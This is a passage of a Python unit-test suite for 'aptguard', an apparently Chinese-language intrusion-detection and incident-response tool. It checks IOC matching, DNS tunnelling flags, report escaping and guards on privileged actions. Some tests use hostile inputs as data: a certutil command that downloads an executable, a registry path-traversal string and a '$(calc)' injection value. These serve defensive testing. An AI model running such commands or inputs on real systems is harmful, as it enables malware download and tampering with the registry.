        self.assertTrue(any("disable" in str(c) for c in calls))


class TestResponseSafety(unittest.TestCase):
    def test_ifeo_path_traversal_blocked(self):
        # 恶意key不能跳出IFEO目录删除任意注册表键
        evil = r"..\..\Software\Microsoft\Windows NT\CurrentVersion\Run"
        r = ex.act_del_ifeo(evil)
        # 非Windows下也不会走到reg命令; 应在参数校验阶段拒绝
        self.assertFalse(r["ok"])
        self.assertIn("已拦截", r["output"])

    def test_builtin_user_blocked_by_sid(self):
        # 改名/中文名的内置Administrator仍能按SID拒绝; 新名字不在黑名单也能挡
        sid = ex._user_sid("Administrateur")  # 法语内置管理员名, 大概率查不到
        if not sid:
            # 查不到SID时 act_del_user 应 fail-closed
            r = ex.act_del_user("some_user_xyz")
            self.assertFalse(r["ok"])
        if sid:
            self.assertIn(sid.rsplit("-", 1)[-1], ex._builtin_user_sids())

    def test_builtin_sid_suffixes(self):
        self.assertEqual(ex._builtin_user_sids(),
                         {"500", "501", "502", "503", "504"})


class TestFinalReview(unittest.TestCase):
    def test_load_json_bom_and_gbk(self):
        import json
        from aptguard.util import load_json
        d = Path(tempfile.mkdtemp())
        p1 = d / "bom.json"
        p1.write_bytes(json.dumps({"a": 1}, ensure_ascii=False).encode("utf-8-sig"))
        self.assertEqual(load_json(str(p1), {}), {"a": 1})
        p2 = d / "gbk.json"
        p2.write_bytes(json.dumps({"note": "测试"}, ensure_ascii=False).encode("gbk"))
        self.assertEqual(load_json(str(p2), {}), {"note": "测试"})
        self.assertTrue((d / "gbk.json.bak").exists())
        self.assertFalse(p2.read_bytes().startswith(bytes.fromhex("efbbbf")))

    def test_dns_response_not_counted_as_query(self):
        from scapy.all import IP, UDP, DNS, DNSQR, DNSRR
        d = DnsTracker()
        ip = IP(src=HOST, dst="8.8.8.8") / UDP(sport=53000, dport=53)
        q = ip / DNS(id=1, rd=1, qr=0, qd=DNSQR(qname="test.example.org", qtype=1))
        d.handle(q, NOW)
        r = ip / DNS(id=1, qr=1, qd=DNSQR(qname="test.example.org", qtype=1),
                     an=DNSRR(rrname="test.example.org", type=1, rdata="1.2.3.4"))
        d.handle(r, NOW + 0.02)
        rec = d.domains["test.example.org"]
        self.assertEqual(rec["count"], 1)
        self.assertEqual(len(rec["ts"]), 1)
        self.assertIn("1.2.3.4", rec["ips"])

    def test_frozen_reads_bundled_config_template(self):
        import sys
        from aptguard import config as cfgmod
        root = Path(tempfile.mkdtemp())
        bundle = Path(tempfile.mkdtemp())
        (bundle / "config.json").write_text('{"web": {"port": 9999}}', encoding="utf-8")
        (bundle / "iocs.json").write_text('{"ips": ["9.9.9.9"]}', encoding="utf-8")
        had = getattr(sys, "frozen", False)
        old_bundle = cfgmod.BUNDLE_DIR
        try:
            sys.frozen = True
            cfgmod.BUNDLE_DIR = bundle
            c = Config(root=root)
            self.assertEqual(c.get("web.port"), 9999)
            self.assertIn("9.9.9.9", c.iocs()["ips"])
        finally:
            cfgmod.BUNDLE_DIR = old_bundle
            if had:
                sys.frozen = True
            else:
                delattr(sys, "frozen")

    def test_installer_and_gitignore_protections(self):
        root = Path(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
        iss = (root / "installer.iss").read_bytes().decode("utf-8-sig")
        self.assertIn("onlyifdoesntexist uninsneveruninstall", iss)
        self.assertIn("chinese.WelcomeLabel2", iss)
        self.assertNotIn("ChineseSimplified.WelcomeLabel2", iss)
        self.assertNotIn('filesandordirs; Name: "{app}\\data"', iss)
        gi = (root / ".gitignore").read_text(encoding="utf-8")
        for pat in ("dist/", "build/", "*.pcap", "**/data/*", "**/captures/*"):
            self.assertIn(pat, gi)


class TestEncoding(unittest.TestCase):
    def test_decode_smart_bom_and_gbk(self):
        text = "中文测试 ABC"
        self.assertEqual(util.decode_smart(text.encode("utf-8-sig")), text)
        self.assertEqual(util.decode_smart(text.encode("utf-16")), text)
        self.assertEqual(util.decode_smart(text.encode("utf-16-be")), text)
        self.assertEqual(util.decode_smart(text.encode("gbk")), text)

    def test_hosts_file_encodings(self):
        from aptguard.collectors import startup
        text = "127.0.0.1 localhost\r\n1.2.3.4 www.microsoft.com\r\n"
        for enc in ("utf-8", "gbk", "utf-16"):
            p = Path(tempfile.mkdtemp()) / "hosts"
            p.write_bytes(text.encode(enc))
            out = startup.hosts_file(path=p)
            self.assertTrue(any("www.microsoft.com" in x for x in out["suspicious"]))

    def test_feed_gbk_plain(self):
        from aptguard import intel_feed
        p = Path(tempfile.mkdtemp()) / "feed.txt"
        p.write_bytes("1.2.3.4\nevil.example.com\n".encode("gbk"))
        parsed, fmt = intel_feed.load_feed(str(p))
        self.assertEqual(fmt, "plain")
        self.assertEqual(parsed["ips"][0]["value"], "1.2.3.4")
        self.assertEqual(parsed["domains"][0]["value"], "evil.example.com")

    def test_report_shows_enrichment_trace(self):
        from aptguard.report import build_report
        from aptguard.server import AppState
        from aptguard.capture import CaptureEngine
        cfg = Config(root=tempfile.mkdtemp())
        t, d = FlowTable(), DnsTracker()
        st = AppState(cfg, t, d, CaptureEngine(t, d))
        st.all_findings = lambda: [{
            "id": "x", "severity": "high", "title": "恶意域名通信", "description": "",
            "evidence": ["目标: 1.2.3.4"], "attack": {}, "families": [], "commands": [],
            "intel": {"enrichment": [{"indicator": "evil.com", "source": "builtin",
                                       "family": "cobaltstrike", "confidence": 90,
                                       "tags": ["c2"]}]},
            "recommendation": "封禁", "time": NOW,
        }]
        html = build_report(st)
        self.assertIn("溯源依据", html)
        self.assertIn("evil.com", html)
        self.assertIn("cobaltstrike", html)

    def test_report_escapes_js_line_separators(self):
        from aptguard.report import build_report
        from aptguard.server import AppState
        from aptguard.capture import CaptureEngine
        cfg = Config(root=tempfile.mkdtemp())
        t, d = FlowTable(), DnsTracker()
        st = AppState(cfg, t, d, CaptureEngine(t, d))
        st.all_findings = lambda: [{
            "id": "x", "severity": "high", "title": "A\u2028B", "description": "",
            "evidence": [], "attack": {}, "families": [], "commands": [],
            "intel": {}, "recommendation": "", "time": NOW,
        }]
        html = build_report(st)
        self.assertIn("\\u2028", html)
        self.assertNotIn("A\u2028B", html)

    def test_windows_script_encodings(self):
        root = Path(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
        for p in root.glob("*.bat"):
            b = p.read_bytes()
            self.assertEqual(b.count(b"\r\n"), b.count(b"\n"), p.name)
            b.decode("gbk")
        b = (root / "installer.iss").read_bytes()
        self.assertTrue(b.startswith(b"\xef\xbb\xbf"))
        self.assertEqual(b.count(b"\r\n"), b.count(b"\n"))


class TestIncidentHardening(unittest.TestCase):
    def test_flow_sample_budget(self):
        try:
            from scapy.all import IP, TCP
        except Exception:
            self.skipTest("scapy not installed")
        t = FlowTable()
        t.set_host_ips({HOST})
        t.MAX_SAMPLES, t.TS_KEEP = 10, 4
        for i in range(5):
            for j in range(3):
                p = IP(src=HOST, dst="8.8.8.8") / TCP(sport=50000 + i, dport=443)
                p.time = NOW + i * 10 + j
                t.on_packet(p)
        stored = sum(len(f["ts_src"]) + len(f["ts_dst"]) for f in t.flows.values())
        self.assertLessEqual(t._sample_count, 10)
        self.assertLessEqual(stored, 10)
        self.assertTrue(all("ts" not in f for f in t.flows.values()))

    def test_dns_sample_budget(self):
        try:
            from scapy.all import IP, UDP, DNS, DNSQR
        except Exception:
            self.skipTest("scapy not installed")
        d = DnsTracker()
        d.MAX_TS_SAMPLES, d.TS_KEEP = 5, 3
        for i in range(3):
            for j in range(3):
                p = IP(src=HOST, dst="8.8.8.8") / UDP(sport=53000, dport=53) / \
                    DNS(id=i * 3 + j, qr=0, qd=DNSQR(qname="d%d.example.org" % i))
                d.handle(p, NOW + i * 10 + j)
        stored = sum(len(r.get("ts") or ()) for r in d.domains.values())
        self.assertLessEqual(d._ts_count, 5)
        self.assertLessEqual(stored, 5)

    def test_ioc_suffix_match_is_indexed(self):
        iocs = {"evil%d.com" % i for i in range(50000)}
        doms = ["normal%d.com" % i for i in range(1000)]
        import time
        t0 = time.time()
        hits = sum(bool(analyzer._ioc_domain_match(d, iocs)) for d in doms)
        self.assertLess(time.time() - t0, 1.0)
        self.assertEqual(hits, 0)
        self.assertEqual(analyzer._ioc_domain_match("sub.evil42.com", iocs), "evil42.com")

    def test_ioc_limits_and_meta_cache(self):
        c = Config(root=tempfile.mkdtemp())
        c.MAX_IOCS_PER_TYPE, c.MAX_IOC_TOTAL = 2, 2
        self.assertFalse(c.save_iocs({"domains": ["a.com", "b.com", "c.com"]}))
        self.assertFalse(c.save_iocs({"domains": ["x" * 513]}))
        c.MAX_IOCS_PER_TYPE, c.MAX_IOC_TOTAL = 50000, 100000
        c.save_iocs({"domains": [{"value": "evil.com", "family": "cobaltstrike",
                                   "confidence": 90, "tags": ["c2"]}]})
        self.assertEqual(c.ioc_meta("evil.com")["family"], "cobaltstrike")
        self.assertIs(c.ioc_meta("evil.com"), c.ioc_meta("evil.com"))  # 索引缓存命中

    def test_local_ioc_enrichment_evidence(self):
        from aptguard import ir_intel
        c = Config(root=tempfile.mkdtemp())
        c.save_iocs({"domains": [{"value": "evil.com", "family": "cobaltstrike",
                                   "confidence": 92, "tags": ["c2"]}]})
        f = {"id": "x", "intel": {"domains": ["evil.com"]}}
        ir_intel.enrich_finding(f, c)
        self.assertEqual(f["intel"]["builtin_family"], "cobaltstrike")
        self.assertEqual(f["intel"]["builtin_confidence"], 92)
        self.assertEqual(f["intel"]["enrichment"][0]["source"], "manual")

    def test_inbound_download_not_exfil(self):
        cfg, t = new_config(), new_table()
        make_flow(t, "7.7.7.7", HOST, 40000, 80,
                  nbytes=200 * 1024 * 1024, out=200 * 1024 * 1024, last=NOW)
        fs = analyzer.analyze(t, DnsTracker(), cfg, cfg.iocs())
        self.assertFalse(any("外传" in f["title"] for f in fs))

    def test_inbound_ioc_uses_block_in(self):
        cfg, t = new_config(), new_table()
        cfg.save_iocs({"ips": ["6.6.6.6"]})
        make_flow(t, "6.6.6.6", HOST, 40000, 443, last=NOW)
        fs = analyzer.analyze(t, DnsTracker(), cfg, cfg.iocs())
        f = next(x for x in fs if "IOC地址" in x["title"])
        self.assertEqual(f["actions"][0]["type"], "block_ip_in")

    def test_intel_lookup_requires_post_and_token(self):
        from aptguard.server import AppState, create_app
        from aptguard.capture import CaptureEngine
        from aptguard import intel_lookup
        cfg = Config(root=tempfile.mkdtemp())
        cfg.set_section("intel", {"online_lookup": True, "provider": "vt",
                                  "api_key": "TESTKEY", "cache_ttl": 99999})
        t, d = FlowTable(), DnsTracker()
        st = AppState(cfg, t, d, CaptureEngine(t, d))
        old_cache, old_http = intel_lookup.CACHE_PATH, intel_lookup._http_json
        called = []
        try:
            intel_lookup.CACHE_PATH = Path(tempfile.mkdtemp()) / "cache.json"
            intel_lookup._http_json = lambda url, headers=None, timeout=12: (
                called.append((url, headers)) or
                {"data": {"attributes": {"last_analysis_stats": {"malicious": 1}}}})
            client = create_app(st).test_client()
            r = client.post("/api/intel/lookup", json={"type": "ip", "value": "8.8.8.8"},
                            headers={"Host": "127.0.0.1"})
            self.assertEqual(r.status_code, 403)
            self.assertEqual(len(called), 0)
            tok = client.get("/api/overview", headers={"Host": "127.0.0.1"}).get_json()["csrf_token"]
            r = client.post("/api/intel/lookup", json={"type": "ip", "value": "8.8.8.8", "token": tok},
                            headers={"Host": "127.0.0.1"})
            self.assertEqual(r.status_code, 200)
            self.assertEqual(len(called), 1)
        finally:
            intel_lookup.CACHE_PATH, intel_lookup._http_json = old_cache, old_http

    def test_sensitive_trailing_dot(self):
        from aptguard.intel_lookup import is_sensitive
        self.assertTrue(is_sensitive("service.local."))
        self.assertTrue(is_sensitive("pc-001."))

    def test_security_headers_and_lan_token(self):
        from aptguard.server import AppState, create_app
        from aptguard.capture import CaptureEngine
        cfg = Config(root=tempfile.mkdtemp())
        t, d = FlowTable(), DnsTracker()
        st = AppState(cfg, t, d, CaptureEngine(t, d))
        st.require_access_token = True
        client = create_app(st).test_client()
        self.assertEqual(client.get("/", headers={"Host": "127.0.0.1"}).status_code, 403)
        r = client.get("/?token=" + st.access_token, headers={"Host": "127.0.0.1"})
        self.assertEqual(r.status_code, 200)
        self.assertIn("X-Frame-Options", r.headers)
        self.assertEqual(r.headers["X-Frame-Options"], "DENY")
        r.close()
        client.get("/api/overview", headers={"Host": "127.0.0.1"}).close()

    def test_packaged_templates_are_sanitized(self):
        import json
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        with open(os.path.join(root, "config.example.json"), encoding="utf-8") as fh:
            cfg = json.load(fh)
        self.assertFalse(cfg.get("intel", {}).get("api_key"))
        self.assertFalse(cfg["intel"]["online_lookup"])
        for sec in ("web", "capture", "analysis", "collect", "intel"):
            self.assertEqual(set(cfg.get(sec, {})), set(DEFAULT_CONFIG.get(sec, {})), sec)
        with open(os.path.join(root, "iocs.example.json"), encoding="utf-8") as fh:
            iocs = json.load(fh)
        self.assertEqual(sum(len(iocs[k]) for k in Config.IOC_KEYS), 0)
        with open(os.path.join(root, "APTGuard.spec"), encoding="utf-8") as fh:
            spec = fh.read()
        self.assertIn(".packaged", spec)
        self.assertIn("os.path.abspath(SPECPATH)", spec)

    def test_incident_export_outputs_html_and_json(self):
        import main as app_main
        from aptguard import demo_data
        from aptguard.server import AppState
        from aptguard.capture import CaptureEngine
        cfg = Config(root=tempfile.mkdtemp())
        cfg.demo_iocs = dict(demo_data.DEMO_IOCS)
        t, d = FlowTable(), DnsTracker()
        st = AppState(cfg, t, d, CaptureEngine(t, d))
        st.system = demo_data.build_demo_system()
        st.system_time = NOW
        old = app_main.DATA_DIR
        try:
            app_main.DATA_DIR = Path(tempfile.mkdtemp())
            html, js = app_main.export_incident(st)
            self.assertTrue(html.exists() and js.exists())
            self.assertIn("APTGuard", html.read_text(encoding="utf-8")[:500])
            import json
            data = json.loads(js.read_text(encoding="utf-8"))
            self.assertIn("findings", data)
            self.assertIn("chains", data)
        finally:
            app_main.DATA_DIR = old

    def test_audit_params_and_atomic_write(self):
        self.assertIn("_truncated", ex._safe_params({"x": "a" * 10000}))
        from aptguard.util import atomic_write_text
        p = Path(tempfile.mkdtemp()) / "x.json"
        atomic_write_text(p, '{"ok":true}')
        self.assertEqual(p.read_text(), '{"ok":true}')
        self.assertEqual(list(p.parent.glob(".aptguard-*.tmp")), [])


class TestHotPath(unittest.TestCase):
    def setUp(self):
        try:
            from scapy.all import IP, TCP, Raw
        except Exception:
            self.skipTest("scapy not installed")
        self.IP, self.TCP, self.Raw = IP, TCP, Raw

    def test_incremental_stats_hist_and_direction_samples(self):
        t = new_table()
        out_pkt = self.IP(src=HOST, dst="8.8.8.8") / self.TCP(sport=50000, dport=443) / self.Raw(b"x" * 100)
        out_pkt.time = NOW
        in_pkt = self.IP(src="8.8.8.8", dst=HOST) / self.TCP(sport=443, dport=50000) / self.Raw(b"y" * 50)
        in_pkt.time = NOW + 1
        t.on_packet(out_pkt)
        t.on_packet(in_pkt)
        s = t.stats_summary()
        self.assertEqual(s["packets"], 2)
        self.assertEqual(s["bytes"], len(out_pkt) + len(in_pkt))
        f = list(t.flows.values())[0]
        self.assertEqual(len(f["ts_src"]), 1)
        self.assertEqual(len(f["ts_dst"]), 1)
        self.assertEqual(f["bytes_out"], len(out_pkt))
        self.assertEqual(list(t.out_samples(f)), [NOW])
        tl = t.timeline(NOW + 10)
        self.assertEqual(sum(r["pkts"] for r in tl), 2)


class TestCaching(unittest.TestCase):
    def test_all_findings_cache_and_invalidation(self):
        from aptguard.server import AppState
        from aptguard.capture import CaptureEngine
        cfg = new_config()
        t = new_table()
        dns = DnsTracker()
        eng = CaptureEngine(t, dns)
        t.set_host_ips({HOST})  # engine 初始化会刷新为真实IP, 测试重置
        st = AppState(cfg, t, dns, eng)
        make_flow(t, HOST, "8.8.8.8", 50000, 443,
                  nbytes=200 * 1024 * 1024, out=200 * 1024 * 1024)
        a = st.all_findings()
        b = st.all_findings()
        self.assertIs(a, b)  # 命中缓存, 同一对象
        cfg.save_iocs({"ips": ["8.8.8.8"]})
        st._net_cache = (0, (-1, -1), [])  # 模拟 /api/iocs 保存后的缓存重置
        c = st.all_findings()
        self.assertIsNot(a, c)
        self.assertTrue(any("IOC" in f["title"] for f in c))

    def test_system_findings_cache(self):
        from aptguard.server import AppState
        from aptguard.capture import CaptureEngine
        cfg = new_config()
        t = new_table()
        dns = DnsTracker()
        eng = CaptureEngine(t, dns)
        st = AppState(cfg, t, dns, eng)
        st.system = {"supported": True, "processes": [], "autostart": {}, "events": {}}
        st.system_time = NOW
        a = st.system_findings()
        self.assertIs(a, st.system_findings())


class TestRunCmd(unittest.TestCase):
    def test_stderr_kept_on_failure(self):
        if util.IS_WINDOWS:
            self.skipTest("posix only")
        rc, out = util.run_cmd(["ls", "/definitely_missing_xyz_123"], timeout=5)
        self.assertNotEqual(rc, 0)
        self.assertIn("[stderr]", out)


class TestBuiltinIocAndFallback(unittest.TestCase):
    """内置高置信IOC参与匹配 + 在线查询provider自动降级"""

    def test_builtin_ioc_triggers_network_alert(self):
        from scapy.all import Ether, IP, TCP, Raw
        cfg = new_config()
        t = new_table()
        t.set_host_ips(["192.168.1.10"])
        p = Ether() / IP(src="192.168.1.10", dst="185.234.218.103") / \
            TCP(sport=50000, dport=3333, flags="PA") / Raw(b"x" * 100)
        p.time = NOW
        t.on_packet(p)
        fs = analyzer.analyze(t, DnsTracker(), cfg, cfg.iocs())
        self.assertTrue(any("IOC" in x["title"] for x in fs),
                        "内置高置信IP未产生IOC告警")

    def test_intel_provider_fallback(self):
        import aptguard.intel_lookup as il
        cfg = new_config()
        class OC:
            def __init__(s, b, p): s.b, s.p = b, p
            def get(s, k, d=None):
                if k == "intel":
                    x = dict(s.b.get("intel", {}))
                    x["online_lookup"] = True
                    x["provider"] = s.p
                    return x
                return s.b.get(k, d)
        # 缓存重定向到临时目录，避免测试删除/写入真实运行数据。
        from unittest import mock
        cache_dir = tempfile.mkdtemp()
        orig = il._http_json
        orig_cache = il.CACHE_PATH
        il.CACHE_PATH = Path(cache_dir) / "intel_cache.json"
        # 纯mock: 主源故障, 备用源返回固定结果(不依赖网络)
        def fake_json(url, *a, **k):
            if "ip-api.com" in url:
                raise Exception("模拟主源故障")
            if "ipinfo.io" in url:
                return {"country": "US", "city": "Mountain View", "org": "Google LLC"}
            return orig(url, *a, **k)
        il._http_json = fake_json
        try:
            r = il.lookup("ips", "8.8.8.8", OC(cfg, "ip-api"))
            self.assertTrue(r["queried"])
            self.assertIn("自动降级", (r.get("data") or {}).get("source", ""))
            self.assertEqual((r.get("data") or {}).get("country"), "US")
        finally:
            il._http_json = orig
            il.CACHE_PATH = orig_cache


class TestWindowsCompatibility(unittest.TestCase):
    """Win7核心兼容性: PS2.0进程采集 + SYSTEM临时服务参数"""

    def test_ps_cmd_is_ps2_compatible(self):
        from aptguard.collectors.processes import PS_PROC_CMD
        # PS2.0(Win7)没有这些 cmdlet, 不能出现在脚本里
        for bad in ("Get-CimInstance", "ConvertTo-Json"):
            self.assertNotIn(bad, PS_PROC_CMD,
                             "PS脚本含PS3.0+特性 %s, Win7会失败" % bad)
        self.assertIn("Get-WmiObject", PS_PROC_CMD)

    def test_system_service_uses_demand_start(self):
        from aptguard import elevate
        # 模拟非Windows环境, 守卫应优雅拒绝(不实质提权)
        r = elevate.run_as_system("del_reg_value",
                                  {"key": r"HKLM\Software\Test", "name": "X"},
                                  lambda p: "reg delete ...")
        self.assertFalse(r["ok"])
        # 白名单校验: 注入字符被拒
        ok, why = elevate._safe("del_reg_value", {"key": "HKLM\\x", "name": "a$(calc)"})
        self.assertFalse(ok)


class TestReviewOptimizations(unittest.TestCase):
    def test_incident_mode_sets_flag_after_state_creation(self):
        import main
        import inspect
        src = inspect.getsource(main.main)
        setup = src.index("state = AppState")
        self.assertLess(setup, src.index("state.incident_mode"))

    def test_system_requires_all_action_parameters(self):
        from aptguard import elevate
        for action, params in (("del_reg_value", {"key": r"HKLM\Software\X"}),
                               ("task_delete", {}),
                               ("restore_winlogon", {"field": "invalid"})):
            self.assertFalse(elevate._safe(action, params)[0])

    def test_system_command_covers_allowlist(self):
        from aptguard import elevate
        samples = {
            "del_reg_value": {"key": r"HKLM\Software\X", "name": "Y"},
            "del_ifeo": {"key": "taskmgr.exe"},
            "lsa_remove_package": {"field": "security_packages", "pkg": "mimilib"},
            "restore_winlogon": {"field": "Shell"},
            "task_delete": {"name": "X"},
            "service_delete": {"name": "X"},
            "quarantine_file": {"path": r"C:\Temp\x.exe"},
            "remove_startup_file": {"path": r"C:\Temp\x.exe"},
            "wmi_remove_consumer": {"cls": "CommandLineEventConsumer", "name": "C:X"},
            "wmi_remove_filter": {"name": "F:X"},
            "wmi_remove_bindings": {},
        }
        for action in elevate.SYSTEM_ALLOWED:
            self.assertTrue(elevate.system_command(action, samples[action]), action)
        self.assertNotIn('Options\\"taskmgr.exe""',
                         elevate.system_command("del_ifeo", samples["del_ifeo"]))

    def test_system_status_requires_zero_exit_code(self):
        from aptguard import elevate
        from unittest import mock
        import io

        def fake_cmd(cmd, timeout=30):
            if cmd[1] == "create":
                return 0, ""
            if cmd[1] == "start":
                return 1053, "service timeout"
            if cmd[1] == "query":
                return 0, "STATE: 1 STOPPED"
            return 0, ""

        with mock.patch.object(elevate, "IS_WINDOWS", True), \
             mock.patch.object(elevate, "is_admin", lambda: True), \
             mock.patch.object(elevate, "run_cmd", fake_cmd), \
             mock.patch.object(elevate.os.path, "isfile", lambda p: p.endswith(".rc")), \
             mock.patch("builtins.open", lambda *a, **k: io.StringIO("5")):
            r = elevate.run_as_system("del_reg_value",
                                      {"key": r"HKLM\Software\X", "name": "Y"},
                                      'reg delete "HKLM\\Software\\X" /v "Y" /f')
        self.assertFalse(r["ok"])
        self.assertIn("退出码5", r["output"])

    def test_lsa_multi_sz_split(self):
        from aptguard.collectors.registry import _parse_reg_output
        import re
        text = ("HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Lsa\r\n"
                "    Security Packages    REG_MULTI_SZ    "
                "kerberos\\0msv1_0\\0schannel\\0wdigest\r\n")
        data = _parse_reg_output(text)[0]["Security Packages"][1]
        packages = [x for x in re.split(r"\\0|\s+", data) if x]
        self.assertEqual(packages, ["kerberos", "msv1_0", "schannel", "wdigest"])

    def test_local_users_skips_separator(self):
        from unittest import mock
        from aptguard.collectors import startup
        sample = ("\\\\HOST\r\n\r\nUser accounts for \\HOST\r\n\r\n"
                  "--------------------------------\r\nAdministrator Guest\r\n"
                  "fin helpdesk$\r\nThe command completed successfully.")
        with mock.patch.object(startup, "IS_WINDOWS", True), \
             mock.patch.object(startup, "run_cmd", lambda *a, **k: (0, sample)):
            self.assertEqual(startup.local_users(), ["Administrator", "Guest", "fin", "helpdesk$"])

    def test_process_protocol_rejects_line_injection(self):
        import base64
        from unittest import mock
        from aptguard.collectors import processes
        def enc(value):
            return base64.b64encode(value.encode("utf-8")).decode("ascii")
        output = "%d|%s|%s|%s\r\n" % (4321, enc("real.exe"), enc(r"C:\real.exe"), enc("real.exe arg"))
        output += "9999|forged|not-base64|x\r\n"
        with mock.patch.object(processes, "IS_WINDOWS", True), \
             mock.patch.object(processes, "run_cmd", lambda *a, **k: (0, output)):
            rows = processes._proc_details(rapid=True)
        self.assertEqual([r["ProcessId"] for r in rows], ["4321"])

    def test_geoip_ipv6_is_unknown_and_lookup_is_indexed(self):
        from aptguard import geoip
        self.assertIsNone(geoip.is_china_ip("2606:4700:4700::1111"))
        self.assertTrue(geoip.is_china_ip("114.114.114.114"))
        self.assertFalse(geoip.is_china_ip("8.8.8.8"))
        self.assertGreater(len(geoip._NET_STARTS), 0)

    def test_geoip_many_lookups_are_bounded(self):
        import time
        from aptguard import geoip
        start = time.time()
        for i in range(24000):
            geoip.is_china_ip("8.8.8.%d" % (i % 250))
        self.assertLess(time.time() - start, 1.0)

    def test_explanation_does_not_hide_suspicious_path(self):
        from aptguard import explain
        result = explain.explain_item("run_key", "ZoomUpdater",
                                      r"C:\Users\Public\Temp\ZoomUpdater.exe")
        self.assertNotEqual(result["level"], "known_good")

    def test_masquerade_does_not_allow_windows_root(self):
        self.assertTrue(util.looks_masquerade("svchost.exe", r"C:\Windows\svchost.exe"))
        self.assertFalse(util.looks_masquerade("svchost.exe", r"C:\Windows\System32\svchost.exe"))

    def test_certutil_and_cross_source_rules(self):
        cfg = new_config()
        system = {"supported": True, "processes": [], "autostart": {},
                  "events": {"proc_create": [{"time": "2026-01-01 00:00:00",
                      "cmdline": "certutil.exe -urlcache -f http://1.2.3.4/a.exe C:\\a.exe"}]},
                  "security": {"firewall": [{"profile": "域", "state": "DISABLED"}],
                               "prefetch": ["PSEXESVC.EXE-123.pf"]}}
        fs = threat.analyze_system(system, {}, cfg,
                                   [{"severity": "high", "title": "C2", "source": "network"}])
        self.assertIn("进程命令行包含可疑行为", titles(fs))
        self.assertIn("防火墙关闭伴随高危网络活动", titles(fs))
        self.assertIn("Prefetch发现攻击工具执行痕迹", titles(fs))

    def test_demo_iocs_are_not_persisted_and_expired_are_kept(self):
        import json
        cfg = new_config()
        cfg.iocs_path.write_text(json.dumps({"ips": [
            {"value": "1.1.1.1", "source": "manual", "expires": "2000-01-01"},
            {"value": "2.2.2.2", "source": "manual", "expires": ""}],
            "domains": [], "process_names": [], "file_hashes": []}), encoding="utf-8")
        cfg.demo_iocs = {"ips": [{"value": "45.33.20.86", "source": "demo"}]}
        submitted = json.loads(json.dumps(cfg.iocs_full()))
        submitted["ips"] = [x for x in submitted["ips"] if x["value"] == "2.2.2.2"]
        self.assertTrue(cfg.save_iocs(submitted))
        values = {x["value"]: x for x in json.loads(cfg.iocs_path.read_text("utf-8"))["ips"]}
        self.assertIn("1.1.1.1", values)
        self.assertIn("2.2.2.2", values)
        self.assertNotIn("45.33.20.86", values)

    def test_intel_type_aliases_and_hash_privacy(self):
        from aptguard import intel, intel_lookup
        for plural in ("ips", "domains", "file_hashes", "process_names"):
            self.assertTrue(intel.build_urls(plural, "x"))
        self.assertFalse(intel_lookup.is_sensitive("a" * 64, "file_hashes"))
        self.assertTrue(intel_lookup.is_sensitive("10.0.0.1", "ips"))

    def test_ifeo_script_has_balanced_path_quotes(self):
        f = threat.finding("critical", "IFEO", "T1546.012", evidence=["x"],
                           actions=[{"type": "del_ifeo", "params": {"key": "taskmgr.exe"}}])
        for fmt in ("bat", "ps1"):
            script = threat.generate_response_script([f], fmt)
            self.assertIn('Image File Execution Options\\taskmgr.exe" /v Debugger', script)
            self.assertNotIn('Options\\"taskmgr.exe""', script)

    def test_report_dns_flags_present(self):
        from aptguard.capture import CaptureEngine
        from aptguard.server import AppState
        from aptguard.report import build_report
        from collections import Counter
        cfg = new_config()
        table, dns = new_table(), DnsTracker()
        state = AppState(cfg, table, dns, CaptureEngine(table, dns))
        dns.domains["abcdefghijklmnopqrstuvwxyz.t.evil.com"] = {
            "name": "abcdefghijklmnopqrstuvwxyz.t.evil.com", "base": "evil.com",
            "count": 30, "nxdomain": 0, "types": Counter({"TXT": 30}), "ips": set(),
            "txt": ["x"], "first": 1, "last": 2, "max_label_len": 36,
            "max_entropy": 4.5, "ts": deque([1, 2]), "max_txt_len": 180}
        import re, json
        match = re.search(r"var DATA = (\{.*?\});\n", build_report(state), re.S)
        data = json.loads(match.group(1))
        self.assertIn("DNS隧道", data["dns"][0]["flags"])

    def test_flow_pagination_total_and_deltas(self):
        table = new_table()
        for i in range(5):
            make_flow(table, HOST, "8.8.8.8", 50000 + i, 443, nbytes=100 + i,
                      ts_src=[NOW, NOW + 2, NOW + 5], ts_dst=[NOW + 1])
        page = table.list_flows(limit=2, offset=2)
        self.assertEqual(len(page), 2)
        self.assertEqual(page[0]["deltas"], [2.0, 3.0])
        self.assertEqual(table.count_flows(), 5)

    def test_offline_timeline_uses_capture_reference(self):
        import time
        table = new_table()
        table.hist = {NOW - 7200: 3, NOW - 600: 7}
        rows = table.timeline(time.time())
        self.assertEqual([r["pkts"] for r in rows], [3, 7])

    def test_system_blocks_ifeo_traversal(self):
        from aptguard import elevate
        self.assertFalse(elevate._safe("del_ifeo", {"key": "..\\Run"})[0])
        self.assertFalse(elevate._safe("del_reg_value", {"key": r"HKLM\Software\..\Run", "name": "X"})[0])


if __name__ == "__main__":
    unittest.main()
